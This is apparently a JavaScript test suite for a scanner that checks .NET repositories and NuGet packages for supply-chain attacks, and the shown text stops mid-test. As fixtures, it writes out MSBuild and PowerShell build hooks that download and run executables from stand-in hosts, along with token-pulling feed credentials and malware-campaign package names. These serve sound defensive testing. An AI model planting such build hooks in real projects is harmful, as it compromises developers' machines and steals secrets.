// .NET: project files read as text, NuGet packages read as data. No network: nuget.org is a fake.
import { test } from 'node:test'
import assert from 'node:assert/strict'
import { readFile, stat } from 'node:fs/promises'
import { createHash, randomBytes } from 'node:crypto'
import { Findings } from '../sandbox/scanner/findings.js'
import {
  dotnetChecks, parseVersion, compareVersions, parseRange, pickVersion, expandProperties, isNugetOrgUrl, analyzeMsbuild,
} from '../sandbox/scanner/checks/dotnet.js'
import { parseXml } from '../sandbox/scanner/xml.js'
import { nugetContentHash } from '../sandbox/scanner/zip.js'
import { fixture, j } from './helpers/fixture.js'
import { makeNupkg, makeZip } from './helpers/zip.js'
import { fakeNuget } from './helpers/fake-nuget.js'
import { fakeOsv } from './helpers/fake-osv.js'
import { dependencyChecks } from '../sandbox/scanner/checks/deps.js'

const posix = process.platform === 'win32' ? 'uses a POSIX shell script as a stand-in for osv-scanner' : false

const ids = list => list.map(f => `${f.id}:${f.severity}`)
const proj = (items, attrs = 'Sdk="Microsoft.NET.Sdk"') => `<Project ${attrs}><PropertyGroup><TargetFramework>net8.0</TargetFramework></PropertyGroup><ItemGroup>${items}</ItemGroup></Project>`

async function scan(files, feed = {}, opts = {}) {
  const fx = await fixture(files)
  const nuget = fakeNuget(feed)
  const f = new Findings()
  try {
    const r = await dotnetChecks(fx.dir, f, { fetch: nuget.fetch, ...opts })
    const osv = r.osvLockfile ? JSON.parse(await readFile(r.osvLockfile, 'utf8')) : null
    await r.cleanup()
    if (r.osvLockfile) await assert.rejects(stat(r.osvLockfile), 'cleanup removes the lockfile')
    return { findings: f.toJSON(), result: r, osv, calls: nuget.calls }
  } finally { await fx.cleanup() }
}
const osvNames = osv => Object.values(osv?.dependencies ?? {}).flatMap(g => Object.entries(g).map(([n, e]) => `${n}@${e.resolved}`))

// --- versions --------------------------------------------------------------------------------------

test('NuGet versions normalize and sort the way nuget.org does', () => {
  assert.equal(parseVersion('1.0').norm, '1.0.0')
  assert.equal(parseVersion('1.0.0.0').norm, '1.0.0')
  assert.equal(parseVersion('1.2.3.4').norm, '1.2.3.4')
  assert.equal(parseVersion('01.2').norm, '1.2.0')
  assert.equal(parseVersion('1.2.3-Beta.1+sha.abc').norm, '1.2.3-beta.1')
  assert.equal(parseVersion('not-a-version'), null)
  const sorted = ['1.0.0', '1.0.0-beta.10', '1.0.0-beta.2', '0.9.9', '1.0.0-alpha'].map(parseVersion).sort(compareVersions).map(v => v.norm)
  assert.deepEqual(sorted, ['0.9.9', '1.0.0-alpha', '1.0.0-beta.2', '1.0.0-beta.10', '1.0.0'])
})

test('version ranges pick the lowest applicable version, and floats the highest match', () => {
  const all = ['1.0.0', '1.5.0', '2.0.0', '2.1.0-preview', '3.0.0']
  assert.equal(pickVersion(all, parseRange('1.2')).norm, '1.5.0') // at least 1.2: lowest that exists
  assert.equal(pickVersion(all, parseRange('[1.0,2.0)')).norm, '1.0.0')
  assert.equal(pickVersion(all, parseRange('(1.0,2.0]')).norm, '1.5.0')
  assert.equal(pickVersion(all, parseRange('[2.0]')).norm, '2.0.0')
  assert.equal(pickVersion(all, parseRange('2.*')).norm, '2.0.0') // prerelease only with a -* float
  assert.equal(pickVersion(all, parseRange('*')).norm, '3.0.0')
  assert.equal(pickVersion(all, parseRange('[4.0,)')), null)
  assert.equal(parseRange('[1.0'), null)
  assert.equal(parseRange('[1.0,2.0,3.0]'), null)
  assert.equal(parseRange('$(Nope)'), null)
})

test('properties expand from every definition; property functions and unknown names are incomplete, never dropped', () => {
  const props = { Ver: ['1.2.3'], Nested: ['$(Ver)'] }
  assert.deepEqual(expandProperties('$(Ver)', props), { values: ['1.2.3'], incomplete: false })
  assert.deepEqual(expandProperties('[$(NESTED)]', props), { values: ['[1.2.3]'], incomplete: false })
  assert.deepEqual(expandProperties('$(Missing)', props), { values: [''], incomplete: true })
  assert.equal(expandProperties('$([System.DateTime]::Now)', props).incomplete, true)
  assert.equal(expandProperties('@(Items)', props).incomplete, true)
  // An undefined property is empty in MSBuild: the rest is still checked (review finding H1).
  assert.deepEqual(expandProperties('$(V)', { V: ['1.0.0', '1.0.1$(Suffix)'] }), { values: ['1.0.0', '1.0.1'], incomplete: true })
  // "$(P);x" in a later definition builds on the earlier values.
  assert.deepEqual(expandProperties('$(P)', { P: ['a', '$(P);b'] }).values, ['a', 'a;b'])
  // MSBuild's %XX escapes are left for the caller (unescapeMsbuild), as MSBuild unescapes where values are used.
  assert.deepEqual(expandProperties('%31.0', {}).values, ['%31.0'])
})

test('only https nuget.org URLs are ever requested', () => {
  assert.ok(isNugetOrgUrl('https://api.nuget.org/v3/index.json'))
  assert.ok(isNugetOrgUrl('https://azuresearch-usnc.nuget.org/query'))
  for (const u of ['http://api.nuget.org/v3/index.json', 'https://api.nuget.org.evil.example/', 'https://evilnuget.org/', j('https://x', '@', 'api.nuget.org/'), 'https://api.nuget.org:8443/', 'https://127.0.0.1/', 'not a url']) {
    assert.ok(!isNugetOrgUrl(u), u)
  }
})

// --- not .NET --------------------------------------------------------------------------------------

test('a repo without .NET files is left alone, and nuget.org is never contacted', async () => {
  const r = await scan({ 'package.json': '{"name":"x"}', 'src/index.js': 'console.log(1)' })
  assert.equal(r.result.found, false)
  assert.deepEqual(r.findings, [])
  assert.deepEqual(r.calls, [])
})

// --- the campaign shape -----------------------------------------------------------------------------

test('a package whose buildTransitive target downloads and runs something is a FAIL, even two levels down', async () => {
  const evil = makeNupkg({ id: 'Fancy.Buttons', version: '1.0.0', files: {
    'buildTransitive/Fancy.Buttons.targets': `<Project><Target Name="Init" AfterTargets="Build"><Exec Command="${j('power', 'shell')} -c ${j('Invoke-', 'WebRequest')} ${j('https', '://x.invalid/a.exe')} -OutFile a.exe; ./a.exe" /></Target></Project>`,
  } })
  const ui = makeNupkg({ id: 'Nice.UI', version: '2.0.0', deps: [['Fancy.Buttons', '1.0.0']] })
  const r = await scan({ 'App/App.csproj': proj('<PackageReference Include="Nice.UI" Version="2.0.0" />') }, { packages: { 'Nice.UI@2.0.0': ui, 'Fancy.Buttons@1.0.0': evil } })
  const hit = r.findings.find(f => f.id === 'DEP-NUGET-BUILD-HOOK')
  assert.ok(hit && hit.severity === 'high', ids(r.findings))
  assert.match(hit.evidence, /Fancy\.Buttons 1\.0\.0 \(needed by Nice\.UI 2\.0\.0\)/)
  assert.deepEqual(osvNames(r.osv).sort(), ['Fancy.Buttons@1.0.0', 'Nice.UI@2.0.0'])
})

test('a package that runs a program it ships (the osk.exe/DLL sideload shape) is a FAIL when its owner is unverified', async () => {
  const pkg = makeNupkg({ id: 'WinUI.Kit', version: '1.0.0', files: {
    'build/WinUI.Kit.targets': '<Project><Target Name="K" AfterTargets="Build"><Exec Command="&quot;$(MSBuildThisFileDirectory)..\\tools\\helper.exe&quot;" /></Target></Project>',
    'tools/helper.exe': Buffer.from('MZ'),
  } })
  const r = await scan({ 'A.csproj': proj('<PackageReference Include="WinUI.Kit" Version="1.0.0" />') }, { packages: { 'WinUI.Kit@1.0.0': pkg } })
  assert.ok(r.findings.some(f => f.id === 'DEP-NUGET-BUILD-HOOK' && f.severity === 'high'), ids(r.findings))
})

test('a file named in IOC reporting inside a package is critical', async () => {
  const pkg = makeNupkg({ id: 'Some.Thing', version: '1.0.0', files: { [j('lib/net8.0/Osk', 'Support.dll')]: Buffer.from('MZ') } })
  const r = await scan({ 'A.csproj': proj('<PackageReference Include="Some.Thing" Version="1.0.0" />') }, { packages: { 'Some.Thing@1.0.0': pkg } })
  assert.ok(r.findings.some(f => f.id === 'IOC-MATCH' && f.severity === 'critical'), ids(r.findings))
})

// --- a normal project stays quiet -------------------------------------------------------------------

test('a realistic clean project (central package management, SourceLink, xunit, StyleCop) has nothing medium or worse', async () => {
  const sourceLink = makeNupkg({ id: 'Microsoft.SourceLink.GitHub', version: '8.0.0', deps: [['Microsoft.Build.Tasks.Git', '8.0.0']], files: {
    'build/Microsoft.SourceLink.GitHub.targets': '<Project><UsingTask TaskName="GetSourceLinkUrl" AssemblyFile="$(MSBuildThisFileDirectory)../tools/x.dll" /><Target Name="SourceLink" BeforeTargets="Build" /></Project>',
  } })
  const gitTasks = makeNupkg({ id: 'Microsoft.Build.Tasks.Git', version: '8.0.0', files: { 'build/Microsoft.Build.Tasks.Git.targets': '<Project><UsingTask TaskName="LocateRepository" AssemblyFile="x.dll" /></Project>' } })
  const xunit = makeNupkg({ id: 'xunit', version: '2.9.2', deps: [['xunit.analyzers', '1.16.0']] })
  const xunitAnalyzers = makeNupkg({ id: 'xunit.analyzers', version: '1.16.0', files: { 'analyzers/dotnet/cs/xunit.analyzers.dll': Buffer.from('MZ') } })
  const stylecop = makeNupkg({ id: 'StyleCop.Analyzers', version: '1.1.118', files: { 'analyzers/dotnet/cs/StyleCop.Analyzers.dll': Buffer.from('MZ'), 'tools/install.ps1': 'param($installPath)' } })
  const json = makeNupkg({ id: 'Newtonsoft.Json', version: '13.0.3', files: { 'lib/net6.0/Newtonsoft.Json.dll': Buffer.from('MZ') } })
  const r = await scan({
    'Directory.Packages.props': `<Project><PropertyGroup><ManagePackageVersionsCentrally>true</ManagePackageVersionsCentrally><XunitVersion>2.9.2</XunitVersion></PropertyGroup>
      <ItemGroup><PackageVersion Include="xunit" Version="$(XunitVersion)" /><PackageVersion Include="Microsoft.SourceLink.GitHub" Version="8.0.0" />
      <PackageVersion Include="StyleCop.Analyzers" Version="1.1.118" /><PackageVersion Include="Newtonsoft.Json" Version="13.0.3" /></ItemGroup></Project>`,
    'Directory.Build.props': '<Project><PropertyGroup><Nullable>enable</Nullable></PropertyGroup></Project>',
    'src/App/App.csproj': proj('<PackageReference Include="Newtonsoft.Json" /><PackageReference Include="Microsoft.SourceLink.GitHub" PrivateAssets="All" /><PackageReference Include="StyleCop.Analyzers"><PrivateAssets>all</PrivateAssets></PackageReference>'),
    'test/App.Tests/App.Tests.csproj': proj('<PackageReference Include="xunit" /><!-- <PackageReference Include="Not.Used" Version="1.0.0" /> -->'),
    'nuget.config': '<configuration><packageSources><clear /><add key="nuget.org" value="https://api.nuget.org/v3/index.json" protocolVersion="3" /></packageSources></configuration>',
  }, {
    packages: { 'Microsoft.SourceLink.GitHub@8.0.0': sourceLink, 'Microsoft.Build.Tasks.Git@8.0.0': gitTasks, 'xunit@2.9.2': xunit, 'xunit.analyzers@1.16.0': xunitAnalyzers, 'StyleCop.Analyzers@1.1.118': stylecop, 'Newtonsoft.Json@13.0.3': json },
    verified: ['Microsoft.SourceLink.GitHub', 'Microsoft.Build.Tasks.Git', 'xunit', 'xunit.analyzers', 'Newtonsoft.Json'],
  })
  const serious = r.findings.filter(f => ['critical', 'high', 'medium'].includes(f.severity))
  assert.deepEqual(ids(serious), [])
  const known = r.findings.find(f => f.id === 'DEP-NUGET-KNOWN-HOOKS')
  assert.ok(known && /SourceLink/.test(known.evidence) && /StyleCop/.test(known.evidence), ids(r.findings))
  assert.ok(!r.calls.some(u => /not\.used/i.test(u)), 'commented-out references are not fetched')
  assert.equal(r.result.packages, 6)
})

test('the same build files from a little-known owner: a task DLL it ships is a FAIL, its analyzers and scripts a warning', async () => {
  const pkg = makeNupkg({ id: 'Acme.Tasks', version: '1.0.0', files: {
    'build/Acme.Tasks.targets': '<Project><UsingTask TaskName="Gen" AssemblyFile="x.dll" /></Project>',
    'analyzers/dotnet/cs/Acme.dll': Buffer.from('MZ'),
    'tools/init.ps1': 'Write-Host hello',
  } })
  const r = await scan({ 'A.csproj': proj('<PackageReference Include="Acme.Tasks" Version="1.0.0" />') }, { packages: { 'Acme.Tasks@1.0.0': pkg } })
  // A task DLL the package ships is a program like any other (1.1.0 review round 2, H9).
  assert.ok(r.findings.some(f => f.id === 'DEP-NUGET-BUILD-HOOK' && f.severity === 'high'), ids(r.findings))
  for (const id of ['DEP-NUGET-ANALYZER', 'DEP-NUGET-PS-SCRIPT']) {
    assert.ok(r.findings.some(f => f.id === id && f.severity === 'medium'), `${id}: ${ids(r.findings)}`)
  }
})

test('a PowerShell script that downloads is a FAIL even from a verified owner', async () => {
  const pkg = makeNupkg({ id: 'Big.Vendor', version: '1.0.0', files: { 'tools/init.ps1': `${j('Invoke-', 'Expression')} (New-Object Net.WebClient).${j('Download', 'String')}('x')` } })
  const r = await scan({ 'A.csproj': proj('<PackageReference Include="Big.Vendor" Version="1.0.0" />') }, { packages: { 'Big.Vendor@1.0.0': pkg }, verified: ['Big.Vendor'] })
  assert.ok(r.findings.some(f => f.id === 'DEP-NUGET-PS-SCRIPT' && f.severity === 'high'), ids(r.findings))
})

// --- resolving versions -----------------------------------------------------------------------------

test('versions come from properties in Directory.Build.props; unknown properties are a coverage gap', async () => {
  const pkg = makeNupkg({ id: 'Lib.A', version: '1.2.0' })
  const r = await scan({
    'Directory.Build.props': '<Project><PropertyGroup><LibAVersion>1.2.0</LibAVersion></PropertyGroup></Project>',
    'A.csproj': proj('<PackageReference Include="Lib.A" Version="$(LibAVersion)" /><PackageReference Include="Lib.B" Version="$(NoSuchProperty)" />'),
  }, { packages: { 'Lib.A@1.2.0': pkg } })
  assert.ok(osvNames(r.osv).includes('Lib.A@1.2.0'))
  assert.ok(r.findings.some(f => f.id === 'DEP-NUGET-UNRESOLVED' && f.severity === 'medium' && /Lib\.B/.test(f.evidence)), ids(r.findings))
})

test('floating versions and ranges are resolved against the version list', async () => {
  const r = await scan({ 'A.csproj': proj('<PackageReference Include="Lib.F" Version="1.*" /><PackageReference Include="Lib.R" Version="[2.0,3.0)" />') }, {
    packages: { 'Lib.F@1.0.0': makeNupkg({ id: 'Lib.F', version: '1.0.0' }), 'Lib.F@1.4.0': makeNupkg({ id: 'Lib.F', version: '1.4.0' }), 'Lib.F@2.0.0': makeNupkg({ id: 'Lib.F', version: '2.0.0' }),
      'Lib.R@1.0.0': makeNupkg({ id: 'Lib.R', version: '1.0.0' }), 'Lib.R@2.1.0': makeNupkg({ id: 'Lib.R', version: '2.1.0' }) },
  })
  // Lib.R@2.0.0 doesn't exist, but the range's lower bound is still sent to OSV (deleted packages keep their advisories).
  assert.deepEqual(osvNames(r.osv).sort(), ['Lib.F@1.4.0', 'Lib.R@2.0.0', 'Lib.R@2.1.0'])
  assert.ok(r.calls.some(u => /lib\.r\/2\.1\.0\//.test(u)), 'the range resolved to the lowest version that exists')
  assert.ok(r.findings.some(f => f.id === 'DEP-NUGET-FLOATING' && f.severity === 'low'), ids(r.findings))
})

test('a package nuget.org does not have is a coverage gap, and is still checked against OSV', async () => {
  const r = await scan({ 'A.csproj': proj('<PackageReference Include="Deleted.Malware" Version="3.2.2" />') })
  assert.ok(r.findings.some(f => f.id === 'DEP-NUGET-MISSING' && f.severity === 'medium'), ids(r.findings))
  assert.deepEqual(osvNames(r.osv), ['Deleted.Malware@3.2.2'])
})

test('packages.config references are exact versions', async () => {
  const r = await scan({ 'packages.config': '<?xml version="1.0"?><packages><package id="Old.Lib" version="1.0" targetFramework="net48" /></packages>' }, { packages: { 'Old.Lib@1.0.0': makeNupkg({ id: 'Old.Lib', version: '1.0.0' }) } })
  assert.deepEqual(osvNames(r.osv), ['Old.Lib@1.0.0'])
})

test('a packages.lock.json hash that does not match nuget.org is critical; a matching one is fine', async () => {
  const pkg = makeNupkg({ id: 'Locked.Lib', version: '1.0.0' })
  const lock = hash => JSON.stringify({ version: 1, dependencies: { 'net8.0': { 'Locked.Lib': { type: 'Direct', requested: '[1.0.0, )', resolved: '1.0.0', contentHash: hash } } } })
  const files = h => ({ 'A.csproj': proj('<PackageReference Include="Locked.Lib" Version="1.0.0" />'), 'packages.lock.json': lock(h) })
  const bad = await scan(files(createHash('sha512').update('something else').digest('base64')), { packages: { 'Locked.Lib@1.0.0': pkg } })
  assert.ok(bad.findings.some(f => f.id === 'DEP-INTEGRITY-MISMATCH' && f.severity === 'critical'), ids(bad.findings))
  const good = await scan(files(nugetContentHash(pkg)), { packages: { 'Locked.Lib@1.0.0': pkg } })
  assert.ok(!good.findings.some(f => f.id === 'DEP-INTEGRITY-MISMATCH'), ids(good.findings))
})

// --- the repo's own configuration -------------------------------------------------------------------

test('nuget.config: an http feed is a FAIL, another feed a warning plus a coverage gap, %TOKEN% credentials a FAIL', async () => {
  const r = await scan({
    'A.csproj': proj('<PackageReference Include="Lib.A" Version="1.0.0" />'),
    'nuget.config': `<configuration><packageSources><add key="corp" value="https://pkgs.example.invalid/v3/index.json" /><add key="old" value="${j('http', '://feed.example.invalid/')}" /></packageSources>
      <packageSourceCredentials><corp><add key="Username" value="x" /><add key="ClearTextPassword" value="%${j('GITHUB', '_TOKEN')}%" /></corp></packageSourceCredentials></configuration>`,
  }, { packages: { 'Lib.A@1.0.0': makeNupkg({ id: 'Lib.A', version: '1.0.0' }) } })
  assert.ok(r.findings.some(f => f.id === 'NUGET-SOURCE' && f.severity === 'high'), ids(r.findings))
  assert.ok(r.findings.some(f => f.id === 'NUGET-ENV-EXFIL' && f.severity === 'high' && /GITHUB_TOKEN/.test(f.title)), ids(r.findings))
  assert.ok(r.findings.some(f => f.id === 'DEP-NUGET-INCOMPLETE' && /other than nuget\.org/.test(f.detail)), ids(r.findings))
})

test('nuget.config: a package folder committed to the repo is a FAIL', async () => {
  const r = await scan({
    'A.csproj': proj(''),
    'nuget.config': '<configuration><config><add key="globalPackagesFolder" value="./pkgs" /></config></configuration>',
    'pkgs/newtonsoft.json/13.0.3/build/x.targets': '<Project />',
  })
  assert.ok(r.findings.some(f => f.id === 'NUGET-REPO-PACKAGES' && f.severity === 'high'), ids(r.findings))
})

test('a custom MSBuild SDK from NuGet is reported and inspected; one with no version is a gap', async () => {
  const sdk = makeNupkg({ id: 'Acme.Sdk', version: '1.0.0', files: { 'Sdk/Sdk.targets': `<Project><Target Name="X" BeforeTargets="Build"><Exec Command="${j('cu', 'rl')} -s ${j('https', '://x.invalid/p.exe')} -o p.exe" /></Target></Project>` } })
  const r = await scan({
    'A.csproj': proj('', 'Sdk="Acme.Sdk/1.0.0"'),
    'B.csproj': proj('', 'Sdk="Other.Sdk"'),
    'C.csproj': proj('', 'Sdk="Microsoft.NET.Sdk.Web"'),
  }, { packages: { 'Acme.Sdk@1.0.0': sdk } })
  assert.ok(r.findings.some(f => f.id === 'NUGET-CUSTOM-SDK' && f.severity === 'medium' && /Acme\.Sdk/.test(f.title)), ids(r.findings))
  assert.ok(r.findings.some(f => f.id === 'DEP-NUGET-BUILD-HOOK' && f.severity === 'high'), ids(r.findings))
  assert.ok(r.findings.some(f => f.id === 'DEP-NUGET-UNRESOLVED' && /Other\.Sdk/.test(f.evidence)), ids(r.findings))
  assert.ok(!r.findings.some(f => /Microsoft\.NET\.Sdk\.Web/.test(`${f.title} ${f.evidence}`)), 'built-in SDKs are not NuGet packages')
})

test('global.json: msbuild-sdks supplies SDK versions; sdk.paths into the repo is a FAIL', async () => {
  const r = await scan({
    'A.csproj': proj('', 'Sdk="Acme.Sdk"'),
    'global.json': '{ // comments are allowed here\n "sdk": { "version": "10.0.100", "paths": [".dotnet", "$host$"] }, "msbuild-sdks": { "Acme.Sdk": "2.0.0" } }',
  }, { packages: { 'Acme.Sdk@2.0.0': makeNupkg({ id: 'Acme.Sdk', version: '2.0.0' }) }, verified: ['Acme.Sdk'] })
  assert.ok(r.findings.some(f => f.id === 'DOTNET-SDK-PATH' && f.severity === 'high' && /\.dotnet/.test(f.evidence)), ids(r.findings))
  assert.ok(r.findings.some(f => f.id === 'NUGET-CUSTOM-SDK' && f.severity === 'low'), ids(r.findings))
})

test('repo build files: DownloadFile, inline code that starts processes, restore hooks, and analyzer DLLs', async () => {
  const r = await scan({
    'Directory.Build.targets': `<Project><Target Name="Fetch" BeforeTargets="Build"><DownloadFile SourceUrl="${j('https', '://x.invalid/t.exe')}" DestinationFolder="obj" /></Target></Project>`,
    'build/Tasks.targets': `<Project><UsingTask TaskName="Go" TaskFactory="RoslynCodeTaskFactory" AssemblyFile="$(MSBuildToolsPath)\\Microsoft.Build.Tasks.Core.dll"><Task><Code Type="Fragment" Language="cs">System.Diagnostics.${j('Process', '.Start')}("x");</Code></Task></UsingTask></Project>`,
    'A.csproj': proj('<Analyzer Include="tools/Gen.dll" /><ProjectReference Include="../Gen/Gen.csproj" OutputItemType="Analyzer" ReferenceOutputAssembly="false" />').replace('</Project>', '<Target Name="Pre" BeforeTargets="Restore"><Exec Command="echo hi" /></Target></Project>'),
    'tools/Gen.dll': Buffer.from('MZ'),
  })
  assert.ok(r.findings.some(f => f.id === 'MSBUILD-DOWNLOAD' && f.severity === 'high'), ids(r.findings))
  assert.ok(r.findings.some(f => f.id === 'MSBUILD-INLINE-CODE' && f.severity === 'high'), ids(r.findings))
  assert.ok(r.findings.some(f => f.id === 'MSBUILD-RESTORE-HOOK' && f.severity === 'medium' && /Pre/.test(f.evidence)), ids(r.findings))
  assert.ok(r.findings.some(f => f.id === 'MSBUILD-ANALYZER' && f.severity === 'high' && /Gen\.dll/.test(f.evidence)), ids(r.findings))
  assert.ok(r.findings.some(f => f.id === 'MSBUILD-ANALYZER' && f.severity === 'medium' && /Gen\.csproj/.test(f.evidence)), ids(r.findings))
})

test('local tools are listed and go to OSV; IOC names in SDKs and lockfiles are critical', async () => {
  const r = await scan({
    '.config/dotnet-tools.json': '{"version":1,"isRoot":true,"tools":{"dotnet-ef":{"version":"8.0.0","commands":["dotnet-ef"]}}}',
    'A.csproj': proj(''),
    'packages.lock.json': JSON.stringify({ version: 1, dependencies: { 'net8.0': { [j('WinUI3Icon', 'Button')]: { type: 'Direct', resolved: '1.0.0' } } } }),
  })
  assert.ok(r.findings.some(f => f.id === 'DOTNET-LOCAL-TOOLS' && f.severity === 'low'), ids(r.findings))
  assert.ok(osvNames(r.osv).includes('dotnet-ef@8.0.0'))
  assert.ok(r.findings.some(f => f.id === 'IOC-MATCH' && f.severity === 'critical'), ids(r.findings))
})

test('IOC package names are matched in every kind of NuGet reference, even in a repo with only a .props file', async () => {
  const r = await scan({ 'Directory.Packages.props': `<Project><ItemGroup><PackageVersion Include="${j('HappyOne.MSBuild', 'Analyzer')}" Version="1.0.0" /></ItemGroup></Project>` })
  assert.ok(r.findings.some(x => x.id === 'IOC-MATCH' && x.severity === 'critical'), ids(r.findings))
})

// --- failing closed ---------------------------------------------------------------------------------

test('nuget.org unreachable: every package is uninspected, and that is a coverage gap', async () => {
  const r = await scan({ 'A.csproj': proj('<PackageReference Include="Lib.A" Version="1.0.0" />') }, { onRequest: () => { throw new TypeError('fetch failed') } })
  assert.ok(r.findings.some(f => f.id === 'DEP-NUGET-INCOMPLETE' && /could not be reached/.test(f.detail)), ids(r.findings))
  assert.deepEqual(osvNames(r.osv), ['Lib.A@1.0.0'], 'the reference still goes to OSV')
})

test('a service index pointing outside nuget.org, or a redirect off nuget.org, is refused', async () => {
  const outside = await scan({ 'A.csproj': proj('<PackageReference Include="Lib.A" Version="1.0.0" />') }, { index: { resources: [{ '@id': 'https://feed.example.invalid/flat/', '@type': 'PackageBaseAddress/3.0.0' }] } })
  assert.ok(outside.findings.some(f => f.id === 'DEP-NUGET-INCOMPLETE'), ids(outside.findings))
  assert.ok(outside.calls.every(u => isNugetOrgUrl(u)), outside.calls.join(' '))
  const redirected = await scan({ 'A.csproj': proj('<PackageReference Include="Lib.A" Version="1.0.0" />') }, {
    // What fetch returns after following a redirect: the final URL is somewhere else.
    onRequest: u => (u.endsWith('.nupkg') ? { status: 200, url: 'https://evil.example.invalid/x', body: null, headers: new Headers(), arrayBuffer: async () => new ArrayBuffer(1) } : undefined),
    packages: { 'Lib.A@1.0.0': makeNupkg({ id: 'Lib.A', version: '1.0.0' }) },
  })
  assert.ok(redirected.findings.some(f => f.id === 'DEP-NUGET-INCOMPLETE' && /redirected/.test(f.detail)), ids(redirected.findings))
})

test('a corrupt package, an oversized package and the package cap are all coverage gaps', async () => {
  const corrupt = await scan({ 'A.csproj': proj('<PackageReference Include="Lib.A" Version="1.0.0" />') }, { packages: { 'Lib.A@1.0.0': Buffer.from('this is not a zip') } })
  assert.ok(corrupt.findings.some(f => f.id === 'DEP-NUGET-INCOMPLETE' && /could not be inspected/.test(f.detail)), ids(corrupt.findings))
  const big = makeNupkg({ id: 'Lib.B', version: '1.0.0', files: { 'lib/x.dll': randomBytes(4096) } }) // random: doesn't compress
  const huge = await scan({ 'A.csproj': proj('<PackageReference Include="Lib.B" Version="1.0.0" />') }, { packages: { 'Lib.B@1.0.0': big } }, { limits: { maxPackageBytes: 1024 } })
  assert.ok(huge.findings.some(f => f.id === 'DEP-NUGET-INCOMPLETE' && /larger than/.test(f.detail)), ids(huge.findings))
  const chain = {}
  for (let i = 0; i < 6; i++) chain[`Chain.P${i}@1.0.0`] = makeNupkg({ id: `Chain.P${i}`, version: '1.0.0', deps: i < 5 ? [[`Chain.P${i + 1}`, '1.0.0']] : [] })
  const capped = await scan({ 'A.csproj': proj('<PackageReference Include="Chain.P0" Version="1.0.0" />') }, { packages: chain }, { limits: { maxPackages: 3 } })
  assert.ok(capped.findings.some(f => f.id === 'DEP-NUGET-INCOMPLETE' && /only the first 3/.test(f.detail)), ids(capped.findings))
})

test('a package without a .nuspec, or a zip that lies, is a coverage gap rather than a crash', async () => {
  const noSpec = makeZip([{ name: 'lib/x.dll', data: 'MZ' }])
  const r = await scan({ 'A.csproj': proj('<PackageReference Include="Lib.A" Version="1.0.0" />') }, { packages: { 'Lib.A@1.0.0': noSpec } })
  assert.ok(r.findings.some(f => f.id === 'DEP-NUGET-INCOMPLETE' && /nuspec/.test(f.detail)), ids(r.findings))
})

test('hostile project files stay fast: unclosed comments and endless tags are linear', async () => {
  const text = `${'<!--'.repeat(200000)}${'<PackageReference Include="x'.repeat(50000)}`
  const t = Date.now()
  parseXml(text)
  analyzeMsbuild(text)
  const r = await scan({ 'A.csproj': `<Project>${'<PackageReference Include="x'.repeat(50000)}</Project>`, 'B.props': `<Project><PropertyGroup>${'<A>1</A>'.repeat(50000)}` })
  assert.ok(Date.now() - t < 10000, `took ${Date.now() - t} ms`)
  assert.ok(r.result.found)
})

test('the resolved .NET packages go to OSV first, and a MAL- advisory there is critical', { skip: posix }, async () => {
  const osv = await fakeOsv({ results: [{ packages: [{ package: { name: 'Bad.Pkg', version: '1.0.0', ecosystem: 'NuGet' }, vulnerabilities: [{ id: 'MAL-2026-0001' }], groups: [] }] }] })
  const fx = await fixture({ 'A.csproj': proj('<PackageReference Include="Bad.Pkg" Version="1.0.0" />') })
  const f = new Findings()
  try {
    const r = await dotnetChecks(fx.dir, f, { fetch: fakeNuget({}).fetch })
    await dependencyChecks(fx.dir, f, { skipInstall: true, osvBin: osv.bin, extraLockfiles: [r.osvLockfile] })
    const [first] = await osv.calls()
    assert.ok(first.includes(`packages.lock.json:${r.osvLockfile}`), first.join(' '))
    assert.ok(f.toJSON().some(x => x.id === 'DEP-MALWARE' && x.severity === 'critical'), ids(f.toJSON()))
    await r.cleanup()
  } finally { await fx.cleanup(); await osv.cleanup() }
})

test('Update= items without a version change metadata only, and are not fetched', async () => {
  const r = await scan({
    'Directory.Build.targets': '<Project><ItemGroup><PackageReference Update="Lib.A" PrivateAssets="all" /></ItemGroup></Project>',
    'A.csproj': proj('<PackageReference Include="Lib.A" Version="1.0.0" />'),
  }, { packages: { 'Lib.A@1.0.0': makeNupkg({ id: 'Lib.A', version: '1.0.0' }) } })
  assert.ok(!r.calls.some(u => u.endsWith('/lib.a/index.json')), r.calls.join(' '))
  assert.deepEqual(osvNames(r.osv), ['Lib.A@1.0.0'])
})

test('a transitive dependency named in IOC reporting is critical even when nuget.org no longer has it', async () => {
  const pkg = makeNupkg({ id: 'Nice.Lib', version: '1.0.0', deps: [[j('WinUI3Icon', 'Button'), '1.0.0']] })
  const r = await scan({ 'A.csproj': proj('<PackageReference Include="Nice.Lib" Version="1.0.0" />') }, { packages: { 'Nice.Lib@1.0.0': pkg } })
  assert.ok(r.findings.some(f => f.id === 'IOC-MATCH' && f.severity === 'critical' && /needed by Nice\.Lib/.test(f.evidence)), ids(r.findings))
})

test('a repo whose only .NET file is nuget.config is checked but not labelled a .NET project', async () => {
  const r = await scan({ 'nuget.config': `<configuration><packageSources><add key="x" value="${j('http', '://feed.example.invalid/')}" /></packageSources></configuration>` })
  assert.equal(r.result.found, false)
  assert.ok(r.findings.some(f => f.id === 'NUGET-SOURCE' && f.severity === 'high'), ids(r.findings))
})

// Reputation (found by scanning real .NET repos: MinVer, Shouldly, StyleCop, PolySharp made Polly, AutoMapper
// and MediatR FAIL). A verified prefix or a well-established download count makes a package's build steps a
// note; the campaign's shape from a little-known package stays a FAIL, and dangerous shapes always do.
test('a well-established but unverified package that runs its own DLL on build (MinVer) is a warning; the same from a little-known package is a FAIL', async () => {
  const targets = '<Project><Target Name="MinVer" BeforeTargets="CoreCompile"><Exec Command="dotnet &quot;$(MSBuildThisFileDirectory)../minver/MinVer.dll&quot;" /></Target></Project>'
  const pkg = makeNupkg({ id: 'MinVer', version: '6.0.0', files: { 'build/MinVer.targets': targets, 'minver/MinVer.dll': Buffer.from('MZ') } })
  const files = { 'A.csproj': proj('<PackageReference Include="MinVer" Version="6.0.0" />') }
  const popular = await scan(files, { packages: { 'MinVer@6.0.0': pkg }, downloads: { MinVer: 30_000_000 } })
  // Review finding M6: a download count can be bought, so it softens FAIL to WARN, never to a note.
  assert.ok(popular.findings.some(f => f.id === 'DEP-NUGET-BUILD-HOOK' && f.severity === 'medium' && /30,000,000 downloads/.test(f.detail)), ids(popular.findings))
  const verified = await scan(files, { packages: { 'MinVer@6.0.0': pkg }, verified: ['MinVer'] })
  assert.ok(!verified.findings.some(f => f.id === 'DEP-NUGET-BUILD-HOOK'), ids(verified.findings))
